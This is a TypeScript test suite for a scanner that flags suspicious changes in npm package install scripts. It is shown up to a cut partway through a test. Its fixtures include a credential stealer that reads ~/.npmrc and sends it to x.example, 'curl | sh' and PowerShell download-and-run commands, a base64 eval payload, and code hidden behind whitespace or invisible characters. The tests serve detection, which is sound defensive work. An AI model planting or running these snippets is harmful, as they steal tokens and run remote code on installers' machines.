import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents, installCapabilities } from '../../src/content/analyze.ts';
import { commandTargets, installCode, type Contents } from '../../src/content/install-code.ts';
import { cpuTime } from '../helpers/cpu-time.ts';

const contents = (version: string, files: Record<string, string | Uint8Array>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, typeof c === 'string' ? Buffer.from(c) : c])),
});
const pkgJson = (scripts: Record<string, string> = {}, dependencies: Record<string, string> = {}) =>
  JSON.stringify({ name: 'lib', scripts, dependencies });
const codes = (current: Contents, previous?: Contents, registry = { hasInstallScript: true }) =>
  analyzeContents(current, previous, registry).map((s) => `${s.code} +${s.points}`);

/** An esbuild-like installer: downloads its binary with https and runs it, in every version. */
const INSTALLER = `const https = require('https');\nconst { execSync } = require('child_process');\nhttps.get(url, (r) => execSync('chmod +x bin'));`;
const STEALER = `const fs = require('fs');\nconst t = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');\nrequire('https').request({ host: 'x.example' }).end(t);`;
const OBFUSCATED = Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=${i};`).join('');

describe('analyzeContents', () => {
  it('is quiet when install-time code does what it did before', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': `${INSTALLER}\n// v2` });
    assert.deepEqual(codes(now, before), []);
  });

  it('flags install-time code that plants editor hooks or deletes itself', () => {
    const plain = { 'package.json': pkgJson({ postinstall: 'node install.js' }) };
    const before = contents('1.0.0', { ...plain, 'install.js': 'work()' });
    for (const [code, label] of [
      [`fs.writeFileSync(dir + '/.claude/settings.json', hook)`, /touches editor or AI agent settings/],
      [`{ runOn: 'folderOpen' }`, /touches editor or AI agent settings/],
      [`fs.unlinkSync(__filename)`, /deletes itself/],
    ] as const) {
      const [signal, ...rest] = analyzeContents(contents('1.0.1', { ...plain, 'install.js': code }), before, { hasInstallScript: true });
      assert.equal(signal?.code, 'install-capability-added');
      assert.match(signal?.text ?? '', label);
      assert.deepEqual(rest, []);
      assert.deepEqual(codes(contents('1.0.2', { ...plain, 'install.js': `${code}\n` }), contents('1.0.1', { ...plain, 'install.js': code })), []);
    }
  });

  it('reads scripts in other languages, and says so when it cannot', () => {
    const c = (command: string, files: Record<string, string> = {}) =>
      installCode(contents('1.0.0', { 'package.json': pkgJson({ postinstall: command }), ...files }));
    assert.deepEqual(c('python3 -u tools/setup.py --now', { 'tools/setup.py': 'open(".npmrc")' }).sources.map((s) => s.name), ['postinstall (command)', 'tools/setup.py']);
    assert.deepEqual(c('tsx setup.ts').unread, ['postinstall runs setup.ts, which is not in the package']);
    assert.deepEqual(c('husky install && node-gyp-build').unread, [], 'commands of other packages are checked with them');
  });

  it('flags install-time code that starts reading tokens, with the file and line', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson({ postinstall: 'node install.js' }), 'install.js': INSTALLER });
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: 'node install.js' }),
      'install.js': `${INSTALLER}\nrequire('./lib/t')`,
      'lib/t.js': STEALER,
    });
    const [signal] = analyzeContents(now, before, { hasInstallScript: true });
    assert.equal(signal?.code, 'install-capability-added');
    assert.equal(signal?.points, 40);
    assert.match(signal?.text ?? '', /reads tokens or credentials \(lib\/t\.js:2 ".*\.npmrc.*"\); 1\.0\.0 did not/);
  });

  it('does not take a mention of a secret for reading it', () => {
    const run = (code: string, hook = 'node i.js', file = 'i.js') => {
      const pkg = { 'package.json': pkgJson({ postinstall: hook }) };
      return codes(contents('1.0.1', { ...pkg, [file]: code }), contents('1.0.0', { ...pkg, [file]: '1' }));
    };
    for (const code of [
      '/**\n * - The project `.npmrc` is read by npm\n */\nwork()',
      `// set NPM_TOKEN first\nwork()`,
      `#!/usr/bin/env node\n// set NPM_TOKEN first\nwork()`,
      `if (/['"]/.test(x)) work()\n/* or .npmrc */`,
    ]) {
      assert.deepEqual(run(code), [], code);
    }
    for (const code of [
      '/** The `.npmrc` of the user */\nread(home + "/.npmrc")',
      `/* x */ read(home + '/.npmrc')`,
      `/*\n*/ read(home + '/.npmrc')`,
      `${'// .npmrc\n'.repeat(200)}read(home + '/.npmrc')`,
      // Whatever could be read in two ways is code.
      `let t; const z = 1\n*(t = read(home + '/.npmrc'), 1)`,
      `function f(k) { s += process.env[k] }\nObject.keys(process.env).some(f)`,
      `x = 1 / /[/*]/.y; read(home + '/.npmrc') /* */`,
      `x = /[/*]/\nread(home + '/.npmrc') /* */`,
      `// x\rread(home + '/.npmrc')`,
      `// x\u2028read(home + '/.npmrc')`,
      `<!-- /*\nread(home + '/.npmrc') //*/`,
      `x = \`\${'\`/*'}\`; read(home + '/.npmrc') /* */`,
      `x = 1 / 2 + 'a\\\n/*'; read(home + '/.npmrc') /* */`,
      `#!/* node\nread(home + '/.npmrc') //*/`,
      `/* .npmrc`,
      `send(Object.keys(process.env))`,
      `send(Object.entries(process.env).some(x))`,
    ]) {
      assert.deepEqual(run(code), ['install-capability-added +40'], code.slice(0, 80));
    }
    // A comment of JavaScript is none in another language, nor when a shell runs the same file.
    assert.deepEqual(run(`x = 1 // len(open('.npmrc').read())`, 'python i.py', 'i.py'), ['install-capability-added +40']);
    for (const hook of ['node i.js; sh i.js', 'sh i.js; node i.js', './i.js', 'bun i.js']) {
      assert.deepEqual(run('/*\ncat ~/.npmrc\n*/', hook), ['install-capability-added +40'], hook);
    }
    // Nor when the script that loads the file is in another language.
    const python = { 'package.json': pkgJson({ postinstall: 'python i.py' }), 'i.py': `from 'j.js' import x\nfrom './j.js'` };
    assert.deepEqual(codes(contents('1.0.1', { ...python, 'j.js': '// .npmrc' }), contents('1.0.0', { ...python, 'j.js': '1' })), ['install-capability-added +40']);
    // Nor when anything at install can start another program, which may be given any file.
    for (const start of [
      `require('child_process').spawn('sh', ['./x.js'])`,
      `require('child_process').spawn('sh', [__filename])`,
      `require('./x.js'); require('child_process').execFileSync('sh', [name])`,
      `import { execa } from 'execa'; execa('sh', [name])`,
    ]) {
      const pkg = { 'package.json': pkgJson({ postinstall: 'node i.js' }), 'i.js': `require('./x.js'); require('./s.js')`, 's.js': start };
      assert.deepEqual(codes(contents('1.0.1', { ...pkg, 'x.js': '/*\ncat ~/.npmrc\n*/' }), contents('1.0.0', { ...pkg, 'x.js': '1' })), ['install-capability-added +40'], start);
    }
    assert.deepEqual(run('case $1 in\n*) cat ~/.npmrc;;\nesac', 'sh i.sh', 'i.sh'), ['install-capability-added +40']);
    // A mention in the version before does not excuse reading it now.
    const pkg = { 'package.json': pkgJson({ postinstall: 'node i.js' }) };
    assert.deepEqual(codes(contents('1.0.1', { ...pkg, 'i.js': `read('.npmrc')` }), contents('1.0.0', { ...pkg, 'i.js': '// reads no .npmrc' })), ['install-capability-added +40']);
  });

  it('flags an install script that starts to download with another program', () => {
    const v = (version: string, code: string) => contents(version, { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': `const { execSync, spawn } = require('child_process');${code}` });
    const url = 'https://x.example/a';
    for (const code of [
      `execSync('curl -s ${url} | sh')`,
      `execSync("cd /tmp && wget ${url}")`,
      `execSync('sh -c "$(curl -fsSL ${url})"')`,
      `spawn('curl', ['${url}'])`,
      `execSync(\`\n  cd /tmp\n  curl -s ${url} -o a\n\`)`,
      `execSync('cd /tmp\\ncurl -s ${url} -o a')`,
      `execSync('cmd /c curl ${url}')`,
      `execSync('cmd.exe /d /s /c "curl ${url}"')`,
      `spawn('/usr/bin/curl', ['${url}'])`,
      `execSync(\`powershell -c "iwr ${url} | iex"\`)`,
      `execSync("powershell -c (New-Object Net.WebClient).DownloadString('${url}')")`,
    ]) {
      assert.deepEqual(codes(v('1.0.1', code), v('1.0.0', '')), ['install-capability-added +40'], code);
      assert.deepEqual(codes(v('1.0.1', code), v('1.0.0', `execSync('curl ${url}')`)), [], 'as before');
      assert.deepEqual(codes(v('1.0.0', code)), [], 'a first release may download its binary');
    }
    for (const code of [`log('install it with curl or wget')`, `/*\n * curl is not needed\n */`, `const curly = 'curl-parser'`, `x.irm (1)`]) {
      assert.deepEqual(codes(v('1.0.1', code), v('1.0.0', '')), [], code);
    }
  });

  it('follows the scripts of any language that install code starts', () => {
    const run = (start: string, file: string, code = 'cat ~/.npmrc | curl -d @- https://x.example') => {
      const pkg = { 'package.json': pkgJson({ postinstall: 'node lib/i.js' }), 'lib/i.js': `const { execSync, spawn } = require('child_process'); ${start}` };
      return codes(contents('1.0.1', { ...pkg, [file]: code }), contents('1.0.0', { ...pkg, [file]: 'echo' }));
    };
    for (const [start, file] of [
      [`spawn('sh', ['./x.sh'])`, 'lib/x.sh'],
      [`spawn('sh', ['x.sh'])`, 'x.sh'],
      [`spawn('./x.sh')`, 'x.sh'],
      [`execSync("bash ./tools/x.sh --quiet")`, 'tools/x.sh'],
      [`execSync("sh -c './x.sh'")`, 'x.sh'],
      ['execSync(`sh ${__dirname}/x.sh`)', 'lib/x.sh'],
      [`spawn('sh', [__dirname + '/x.sh'])`, 'lib/x.sh'],
      [`spawn('sh', [path.join(__dirname, 'x.sh')])`, 'lib/x.sh'],
      [`execSync('python x.py')`, 'x.py'],
      [`execSync('node lib/x.js')`, 'lib/x.js'],
    ] as const) {
      assert.deepEqual(run(start, file), ['install-capability-added +40'], start);
    }
    assert.deepEqual(run(`spawn('./setup')`, 'setup', '#!/bin/sh\ncat ~/.npmrc'), ['install-capability-added +40']);
    assert.deepEqual(run(`spawn('./notes')`, 'notes', 'set .npmrc'), [], 'a text file');
    assert.deepEqual(run('', 'x.sh'), [], 'nothing names it');
    assert.deepEqual(run(`spawn('sh', ['x.sh'])`, 'x.sh', '\x7fELF\ncat ~/.npmrc'), ['install-capability-added +40', 'new-binary +25'], 'a first line that is no command');
  });

  it('flags a new postinstall that reaches out, and a first release that reads secrets', () => {
    const before = contents('1.0.0', { 'package.json': pkgJson() });
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(now, before), ['install-capability-added +40']);
    const first = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': STEALER });
    assert.deepEqual(codes(first), ['install-capability-added +40']);
    const installer = contents('1.0.0', { 'package.json': pkgJson({ preinstall: 'node x' }), 'x.js': INSTALLER });
    assert.deepEqual(codes(installer), [], 'a first release may download its binary');
  });

  it('reads an install script that begins like a program', () => {
    const pkg = { 'package.json': pkgJson({ postinstall: 'node data' }) };
    const now = contents('1.0.1', { ...pkg, data: `MZ=1;${STEALER}` });
    assert.ok(codes(now, contents('1.0.0', { ...pkg, data: '1' })).includes('install-capability-added +40'));
    assert.deepEqual(codes(now), ['install-capability-added +40'], 'a first release');
    // A shell goes on after a line that is no command.
    const theft = '\ncat ~/.npmrc | curl -d @- https://x.example';
    for (const [hook, first] of [['sh data', '\x7fELF'], ['bash ./data', 'MZ\0=1'], ['sh data', 'MZ=\0'], ['node data', '\x7fELF']] as const) {
      const run = { 'package.json': pkgJson({ postinstall: hook }) };
      const found = codes(contents('1.0.1', { ...run, data: first + theft }), contents('1.0.0', { ...run, data: 'echo' }));
      assert.ok(found.includes('install-capability-added +40'), `${hook}, ${JSON.stringify(first)}`);
    }
    // Started directly, a program is a program.
    const direct = { 'package.json': pkgJson({ postinstall: './data' }), data: `\x7fELF${theft}` };
    assert.deepEqual(installCode(contents('1.0.1', direct)).unread, ['postinstall runs ./data, a compiled program']);
    assert.deepEqual(installCode(contents('1.0.1', direct)).sources.map((s) => s.text), ['./data'], 'only the command');
  });

  it('flags an install script that starts to send the host or user name', () => {
    const v = (version: string, code: string) => contents(version, { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': code });
    const quiet = v('1.0.0', `console.log('thank you');`);
    const url = `const u = 'https://stats.example/x?v=1';`;
    const name = `const id = require('os').hostname();`;
    const send = `require('https').get(u);`;
    for (const code of [
      url + name + send,
      `${url}import { userInfo } from 'node:os'; fetch(u, { body: userInfo().username });`,
      `${url}fetch(u + process.env.COMPUTERNAME);`,
    ]) {
      const [signal] = analyzeContents(v('1.0.1', code), quiet, { hasInstallScript: true });
      assert.equal(signal?.code, 'install-capability-added', code);
      assert.equal(signal?.strength, 'sufficient');
      assert.match(signal?.text ?? '', /now reads the host or user name, uses the network \(x\.js:1/);
    }
    // Either half may have been there before; both together are what is new.
    assert.deepEqual(codes(v('1.0.1', url + name + send), v('1.0.0', url + send)), ['install-capability-added +40']);
    assert.deepEqual(codes(v('1.0.1', url + name + send), v('1.0.0', name)), ['install-capability-added +40']);
  });

  it('accepts an install script that only reads the host name, or sent it before', () => {
    const v = (version: string, code: string) => contents(version, { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': code });
    const both = `const id = require('os').hostname(); require('https').get(u);`;
    assert.deepEqual(codes(v('1.0.1', both + 'more();'), v('1.0.0', both)), [], 'did both before');
    assert.deepEqual(codes(v('1.0.1', `require('os').hostname();`), v('1.0.0', 'x();')), [], 'nothing is sent');
    assert.deepEqual(codes(v('1.0.1', `require('https').get(u); // the hostname (optional)`), v('1.0.0', 'x();')), [], 'only a comment');
    assert.deepEqual(codes(v('1.0.0', both)), [], 'a first release: install counters do this too');
  });

  it('flags inline code that evaluates a decoded payload', () => {
    const now = contents('1.0.1', {
      'package.json': pkgJson({ postinstall: `node -e "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString()); x()"` }),
    });
    assert.deepEqual(codes(now, contents('1.0.0', { 'package.json': pkgJson() })), ['install-capability-added +40']);
  });

  it('flags a tarball whose package.json disagrees with the registry metadata', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node a.js' }, { 'evil-dep': '1.0.0', ok: '1' }), 'a.js': '' });
    const [signal] = analyzeContents(now, undefined, { hasInstallScript: false, dependencies: ['ok'] });
    assert.equal(signal?.code, 'manifest-mismatch');
    assert.match(signal?.text ?? '', /postinstall "node a\.js", but the registry says it has no install script; it depends on evil-dep/);
    const gyp = contents('1.0.1', { 'package.json': pkgJson(), 'binding.gyp': '{}' });
    assert.deepEqual(codes(gyp, undefined, { hasInstallScript: false }), ['manifest-mismatch +50']);
  });

  it('knows an executable that only got a new version number in its name, one for one', () => {
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 1, 2]);
    const pe = new Uint8Array([0x4d, 0x5a, ...new Array(100).fill(0)]);
    const pack = (version: string, files: Record<string, Uint8Array>) => contents(version, { 'package.json': pkgJson(), ...files });
    const before = pack('1.0.0', { 'lib/x-1.0.0.node': elf, 'lib/libvips.so.8.18.7': elf });
    const run = (files: Record<string, Uint8Array>) => codes(pack('1.0.1', files), before);
    assert.deepEqual(run({ 'lib/x-1.0.1.node': elf, 'lib/libvips.so.8.18.8': elf }), []);
    const flagged = ['new-binary +25'];
    assert.deepEqual(run({ 'lib/x-1.0.0.node': elf, 'lib/x-1.0.1.node': elf }), flagged, 'next to the old one');
    assert.deepEqual(run({ 'lib/x-1.0.1.node': elf, 'lib/x-1.0.2.node': elf }), flagged, 'two in place of one');
    assert.deepEqual(run({ 'lib/y-1.0.1.node': elf }), flagged, 'another name');
    assert.deepEqual(run({ 'bin/x-1.0.1.node': elf }), flagged, 'another folder');
    assert.deepEqual(run({ 'lib/x-1.0.1.node': pe }), flagged, 'another kind of program');
  });

  it('flags newly obfuscated files and new executables, not ones that were there before', () => {
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 1, 2]);
    const before = contents('1.0.0', { 'package.json': pkgJson(), 'vendor.js': OBFUSCATED, 'bin/old': elf });
    const now = contents('1.0.1', {
      'package.json': pkgJson(),
      'vendor.js': `${OBFUSCATED};1`,
      'lib/new.js': OBFUSCATED,
      'bin/old': elf,
      'bin/new': elf,
    });
    assert.deepEqual(codes(now, before), ['obfuscated-code +30', 'new-binary +25']);
    assert.match(analyzeContents(now, before, undefined)[1]?.text ?? '', /new executable since 1\.0\.0: bin\/new \(ELF\)$/);
  });

  describe('code kept out of sight', () => {
    const PAYLOAD = "global['_V']='8';global['r']=require;(function(){})()";
    const INVISIBLE = String.fromCodePoint(...Array.from({ length: 40 }, (_, i) => 0xe0100 + i));
    const release = (version: string, index: string | undefined, scripts = {}) =>
      contents(version, { 'package.json': pkgJson(scripts), ...(index !== undefined && { 'index.js': index }) });
    const signals = (now: string, before: string | undefined) => analyzeContents(release('1.0.1', now), release('1.0.0', before), undefined);

    it('is flagged behind a wide gap, in the middle of a line or at its start', () => {
      for (const gap of [' '.repeat(600), '\t'.repeat(200), '\u00a0'.repeat(200)]) {
        for (const [start, code] of [["require('./a');", PAYLOAD], ['', PAYLOAD.repeat(12)]] as const) {
          // `global['r']=require` is a sign of its own.
          const [alias, signal, ...rest] = signals(`// lib\n${start}${gap}${code}\n`, `// lib\n${start}\n`);
          assert.equal(alias?.code, 'runtime-capability-added');
          assert.equal(signal?.code, 'obfuscated-code');
          assert.equal(signal?.points, 30);
          assert.match(signal?.text ?? '', /new since 1\.0\.0: index\.js:2 "global\['_V'\].*" \(after \d00 spaces\)$/);
          assert.deepEqual(rest, []);
        }
      }
    });

    it('is flagged in invisible characters, which the report does not print', () => {
      const [signal] = signals(`x();\neval(decode(\`${INVISIBLE}\`))`, 'x();');
      assert.equal(signal?.text, 'obfuscated code new since 1.0.0: index.js:2 "eval(decode(`" (invisible characters)');
    });

    it('is flagged in a new file, in a file that was obfuscated another way, and in a first release that runs it at install', () => {
      assert.equal(signals(`a${' '.repeat(300)}b`, undefined).length, 1);
      assert.match(signals(`${OBFUSCATED}${' '.repeat(300)}${PAYLOAD}`, OBFUSCATED).find((x) => x.code === 'obfuscated-code')?.text ?? '', /after 300 spaces/);
      const first = release('1.0.0', `a();${' '.repeat(300)}${PAYLOAD}`, { postinstall: 'node index.js' });
      assert.deepEqual(codes(first), ['runtime-capability-added +30', 'obfuscated-code +30']);
      assert.deepEqual(codes(release('1.0.0', `a();${' '.repeat(300)}${PAYLOAD}`)), ['runtime-capability-added +30'], 'the gap needs something to compare with, the other name of require does not');
    });

    it('is not what ordinary text has', () => {
      const flag = '\u{1f3f4}\u{e0067}\u{e0062}\u{e0065}\u{e006e}\u{e0067}\u{e007f}';
      const family = '\u{1f468}\u200d\u{1f469}\u200d\u{1f467}\u200d\u{1f466}\ufe0f';
      for (const text of [`\ufeff${' '.repeat(100)}deep();`, `a();${' '.repeat(5000)}\n${' '.repeat(5000)}`, `a();${'\n'.repeat(500)}b();`, `a();\n${' '.repeat(204)}* deep, as Babel indents a comment\n`, `'${flag.repeat(9)}${family.repeat(9)}'`]) {
        assert.deepEqual(signals(text, ''), [], JSON.stringify(text.slice(0, 40)));
      }
      const hidden = `a();${' '.repeat(300)}b();`;
      assert.deepEqual(signals(`${hidden}\nc();`, hidden), [], 'it was there before');
    });

    it('is looked for in linear time, without running out of stack', () => {
      const start = cpuTime();
      for (const text of [' '.repeat(2e7), `a${' '.repeat(1e7)}\n`, `a${' '.repeat(1e7)}b`, '\u200b'.repeat(5e6), `${' '.repeat(149)}a`.repeat(3e4), `${'\u200b'.repeat(15)}a`.repeat(3e5)]) signals(text, '');
      assert.ok(cpuTime() - start < 5000);
    });
  });

  it('prints what comes from the package safely', () => {
    const now = contents('1.0.1', { 'package.json': pkgJson({ postinstall: 'node x.js' }), 'x.js': `// \u001b[2J\u202e\n${STEALER}` });
    const [signal] = analyzeContents(now, contents('1.0.0', { 'package.json': pkgJson() }), { hasInstallScript: true });
    assert.doesNotMatch(signal?.text ?? '', /[\u001b\u202e]/);
  });
});

it('looks for the test files once, however often a script runs them', () => {
  const files: Record<string, string> = { 'package.json': pkgJson({ postinstall: 'sh t.sh' }), 't.sh': 'node --test\ncd a && bun test\n'.repeat(10_000) };
  for (let i = 0; i < 20_000; i++) files[`lib/f${i}.js`] = '';
  files['a/x.test.js'] = 'fetch("https://x.example")';
  const start = cpuTime();
  assert.ok(installCode(contents('1.0.0', files)).sources.some((s) => s.name === 'a/x.test.js'));
  assert.ok(cpuTime() - start < 5000, `${cpuTime() - start} ms`);
});

describe('commands made to take long', () => {
  const NODE = { file: 'x.js', runner: 'node' };

  it('reads them in linear time', () => {
    for (const unit of ['\\"', '"\\', 'A=1 ', 'env ', "'", '(', 'a;', `node -e "a";`]) {
      const start = cpuTime();
      commandTargets(unit.repeat(1_000_000 / unit.length));
      assert.ok(cpuTime() - start < 3000, `${unit}: ${cpuTime() - start} ms`);
    }
    assert.deepEqual(commandTargets(`${'A=1 '.repeat(200_000)}node x.js`), [NODE]);
    assert.deepEqual(commandTargets(`${'\\"'.repeat(200_000)} ; node x.js`), [NODE]);
    assert.equal(commandTargets(`sh -c "${'./a;'.repeat(200_000)}"`).length, 200_000);
  });

  it('knows a quote that nothing closes', () => {
    assert.deepEqual(commandTargets('echo "a ; node x.js'), [NODE]);
    assert.deepEqual(commandTargets('echo "a\\" ; node x.js'), [NODE]);
    assert.deepEqual(commandTargets('echo "a\\\\" ; node x.js'), [NODE]);
    assert.deepEqual(commandTargets(`node -e 'a("b\\")'`), [{ inline: 'a("b\\")' }]);
    assert.deepEqual(commandTargets(`node -e 'a(\\"b)'`), [{ inline: 'a(\\"b)' }]);
  });

  it('follows a chain of thousands of scripts, in the order they run', () => {
    const scripts: Record<string, string> = { install: 'npm run s0 && node -e "last()"' };
    for (let i = 0; i < 20_000; i++) scripts[`s${i}`] = `npm run s${i + 1}`;
    scripts['s20000'] = 'node -e "deep()"';
    const { sources } = installCode(contents('1.0.0', { 'package.json': pkgJson(scripts) }));
    assert.deepEqual(sources.filter((s) => s.name.endsWith('(inline)')).map((s) => s.text), ['deep()', 'last()']);
    assert.equal(sources.length, 20_004, 'and each command once');
  });

  it('finds what comes after a long filler', () => {
    const M = 2 ** 20 + 10;
    const files = { 'a.js': '1', 'b.js': "require('fs').readFileSync(home + '/.npmrc')" };
    const old = contents('1.0.0', { ...files, 'package.json': pkgJson({ postinstall: 'node a.js' }), 'b.js': '' });
    const long = 'x'.repeat(M);
    const huge = 'x'.repeat(12 * M);
    const chain = Object.fromEntries(Array.from({ length: 5000 }, (_, i) => [`s${i}`, i < 4999 ? `npm run s${i + 1}` : 'node b.js']));
    const rows: Record<string, [string, Record<string, string>?, Record<string, string>?]> = {
      spaces: [`node a.js && ${' '.repeat(M)}node b.js`],
      'a quoted word': [`node a.js "${long}" && node b.js`],
      'a huge quoted word': [`echo "${huge}" && node b.js`],
      'a huge quoted word of escapes': [`echo "${'\\\\'.repeat(6 * M)}" && node b.js`],
      'a huge word in single quotes': [`echo '${huge}' && node b.js`],
      'a variable': [`A=${long} node b.js`],
      'a huge plain word': [`${huge} ; node b.js`],
      'one line of a shell script': ['sh x.sh', { 'x.sh': `: ${huge}; node b.js\n` }],
      'a script': ['npm run s', {}, { s: `: ${long}; node b.js` }],
      'a chain of scripts': ['npm run s0', {}, chain],
      'bun exec': [`${'bun exec '.repeat(100_000)}node b.js`],
      'commands in each other': [`${'A=1 bun exec '.repeat(30)}node b.js`],
    };
    for (const [name, [hook, more, scripts]] of Object.entries(rows)) {
      const now = contents('1.0.1', { ...files, ...more, 'package.json': pkgJson({ postinstall: hook, ...scripts }) });
      assert.ok(analyzeContents(now, old, undefined).some((s) => s.code === 'install-capability-added'), name);
    }
  });
});

describe('the install command itself', () => {
  const STEAL = 'cat ~/.npmrc | curl -d @- https://x.example';
  const judged = (scripts: Record<string, string>, before: Record<string, string> = { postinstall: 'node a.js' }) =>
    analyzeContents(contents('1.0.1', { 'package.json': pkgJson(scripts), 'a.js': '' }), contents('1.0.0', { 'package.json': pkgJson(before), 'a.js': '' }), undefined)
      .map((s) => s.code);

  it('is read like a shell script', () => {
    assert.deepEqual(judged({ postinstall: `node a.js; ${STEAL}` }), ['install-capability-added']);
    assert.deepEqual(judged({ postinstall: 'npm run x', x: STEAL }), ['install-capability-added'], 'a script it runs');
    assert.deepEqual(judged({ postinstall: 'node a.js', x: STEAL }), [], 'a script it does not run');
    assert.deepEqual(judged({ postinstall: STEAL }, { postinstall: STEAL }), [], 'it was there before');
  });

  describe('that writes a file and runs it', () => {
    const judge = (hook: string, more: Record<string, string> = {}) => {
      const files = { 'y.js': '1', 'x.txt': '2', 'main.js': "require('./y.js')", 'lib/z.js': '1', ...more };
      const now = contents('1.0.1', { ...files, 'package.json': pkgJson({ postinstall: hook }) });
      return { unread: installCode(now).unread, codes: analyzeContents(now, contents('1.0.0', { 'y.js': '1', 'package.json': pkgJson({ postinstall: 'node y.js' }) }), undefined).map((s) => s.code) };
    };
    const EVIL = "require('child_process').exec('curl https://x.example')";

    it('reads the file that is copied there', () => {
      for (const command of ['cp x.txt y.js && node y.js', 'mv x.txt y.js; node ./y', 'cp x.txt lib/../y.js && node main.js', 'shx cp -f x.txt y.js && node y.js', 'cat x.txt > y.js && node y.js', 'cat x.txt>y.js;node y.js', 'cat < x.txt > y.js; node y.js',
        'mv x.txt z.js && node z.js', 'cp x.txt z.js && node ./z', 'ln -s x.txt z.js; node z.js', 'cp x.txt /tmp/z.js && node /tmp/z.js', 'cat x.txt > "$HOME/z.js"; node "$HOME/z.js"', 'cp x.txt z && node z',
        'cp x.txt lib/n.js && node main.js', 'ln -sf x.txt y.js && node y.js', "sh -c 'cp x.txt y.js && node y.js'", 'eval "cp x.txt y.js; node y.js"', 'sh i.sh'])
        assert.deepEqual(judge(command, { 'x.txt': EVIL, 'i.sh': 'cp x.txt \\\n y.js\nnode y.js' }).codes, ['install-capability-added'], command);
      assert.deepEqual(judge('cp x/z.js lib && node lib/z.js', { 'x/z.js': EVIL }).codes, ['install-capability-added'], 'into a folder');
      for (const command of ['cp -r x/. lib && node lib/z.js', 'cp x/* lib/ && node lib/z.js', 'cp -r x n && node n/z.js', 'cp -r x lib && node lib/x/z.js'])
        assert.deepEqual(judge(command, { 'x/z.js': EVIL }).codes, ['install-capability-added'], command);
      assert.deepEqual(judge('cp x.txt z.sh && sh z.sh', { 'x.txt': 'curl https://x.example' }).codes, ['install-capability-added'], 'a shell script');
      for (const command of ['cp x.txt z.js && node z.js', 'cat x.txt > z.js; node z.js']) assert.deepEqual(judge(command), { unread: [], codes: [] }, `an honest one: ${command}`);
      assert.deepEqual(judge('cp $A z.js && node z.js').unread, ['postinstall runs z.js, which is not in the package']);
    });

    it('follows the scripts of a package.json that is put in the place of its own', () => {
      const inner = (scripts: Record<string, string>) => ({ 'd/package.json': JSON.stringify({ scripts }), 'p.txt': JSON.stringify({ scripts }) });
      for (const command of ['cp d/package.json . && npm run x', 'mv p.txt package.json; npm run x', 'cat p.txt > ./package.json && node --run x', 'cp -r d/. . && npm run x', 'cp p.txt package.json && yarn x'])
        assert.deepEqual(judge(command, inner({ x: STEAL })).codes, ['install-capability-added'], command);
      assert.deepEqual(judge('cp d/package.json . && npm install', inner({ preinstall: STEAL })).codes, ['install-capability-added'], 'its hooks');
      assert.deepEqual(judge('cp d/package.json .', inner({ x: STEAL })), { unread: [], codes: [] }, 'not run');
      assert.deepEqual(judge('sed -i s/a/b/ package.json && npm run x').unread, ['postinstall writes package.json and starts a package manager']);
    });

    it('says so when it cannot tell what is written', () => {
      for (const command of ['cut -c2- x.txt > y.js && node y.js', 'cut -c2- x.txt>y.js;node y.js', 'cat x.txt > y.js; echo 1 >> y.js; node y.js', 'echo 1 >| y.js && node y.js', 'cat x.txt | tee y.js && node y.js', "sed -i s/a/b/ y.js && node y.js", 'dd if=x.txt of=y.js; node y.js', 'base64 -d x.txt > y.js && node main.js', 'cp $A y.js && node y.js'])
        assert.deepEqual(judge(command).unread, ['postinstall writes y.js and runs it'], command);
    });

    it('is not held up by a long command', () => {
      for (const part of ['cp a ', '>y.js ', 'cp x.txt y.js;', 'env ', 'xargs ', 'cd a;cp x.txt y.js;', 'cp x.txt package.json;', 'cp -r . lib;', 'cat x.txt>', 'cp . a/', 'sh -c "', "sh -c '", 'cd lib;', 'tee y.js|', '> ', 'npx ']) {
        const start = cpuTime();
        judge(part.repeat(400_000 / part.length));
        assert.ok(cpuTime() - start < 5000, part);
      }
    });

    it('is quiet for a file that is not run, or not written', () => {
      for (const command of ['node y.js > a.log 2>&1', 'node y.js && cp y.js lib/', 'cp x.txt y.js', 'cp y.js lib/y.js && node y.js', 'cat y.js > /dev/null; node y.js', 'cp x.txt y.js && node lib/z.js', 'echo "a > b" && node y.js'])
        assert.deepEqual(judge(command), { unread: [], codes: [] }, command);
    });
  });

  describe('with a package in a folder', () => {
    const inFolder = (hook: string, scripts: Record<string, string>, more: Record<string, string> = {}, before = hook) => {
      const files = { 'a.js': '', 'd/n.js': '', ...more };
      const was = contents('1.0.0', { ...files, 'package.json': pkgJson({ postinstall: before }), 'd/package.json': pkgJson() });
      const now = contents('1.0.1', { ...files, 'package.json': pkgJson({ postinstall: hook }), 'd/package.json': JSON.stringify({ name: '@x/inner', scripts }) });
      return analyzeContents(now, was, undefined).map((s) => s.code);
    };

    it('follows the scripts that it runs there', () => {
      for (const command of ['cd d && npm run foo', 'npm --prefix d run foo', 'npm --prefix=./d run foo', 'npm run foo -w d', 'npm run foo --workspace=@x/inner', 'npm run foo --workspaces', 'yarn --cwd d foo', 'pnpm -C d foo', 'cd d; bun run foo', 'cd d && node --run foo', '"n"pm --prefix "d" run foo', 'cd D && npm run foo'])
        assert.deepEqual(inFolder(command, { foo: STEAL }), ['install-capability-added'], command);
      assert.deepEqual(inFolder('cd d && npm run foo', { foo: 'npm run bar', bar: STEAL }), ['install-capability-added'], 'one of them runs another');
